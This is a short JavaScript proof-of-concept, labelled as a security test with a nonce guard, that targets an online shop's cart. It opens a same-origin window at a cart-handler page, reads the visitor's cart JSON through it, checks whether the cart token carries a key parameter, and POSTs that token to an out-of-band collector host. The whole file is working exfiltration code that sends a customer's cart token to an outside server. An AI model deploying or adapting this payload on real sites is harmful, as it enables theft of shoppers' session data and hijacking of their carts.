// SECURITY TEST (mugalatoogin). Guard: acts only when the page was opened with our own test nonce, so other visitors are unaffected.
(async function(){
  var out={origin:location.origin},el=document.getElementById('zqout'),n=new URLSearchParams(location.search).get('n')||'';
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  if(n!=='zq7f31c9e2b4'){el.textContent='{"guard":"not our test"}';return}
  try{
    var w=window.open('/pages/cart-handler','zqw','width=300,height=200');
    for(var i=0;i<60;i++){await S(250);try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    var c=await (await w.fetch('/cart.js')).json();w.close();out.items=c.item_count;out.hasKey=/\?key=/.test(c.token);
    if(out.hasKey){await fetch('https://p6cvp1rp5w9y8jxujynkz5rm8cti7hl2u.oob.whatisthisington.com/b1c898c81bce83776aad9ffcf2ae5f7dc',{method:'POST',mode:'no-cors',body:JSON.stringify({cart:c.token})});out.sent=true}
  }catch(e){out.ex=String(e)}
  el.textContent=JSON.stringify(out);
})();
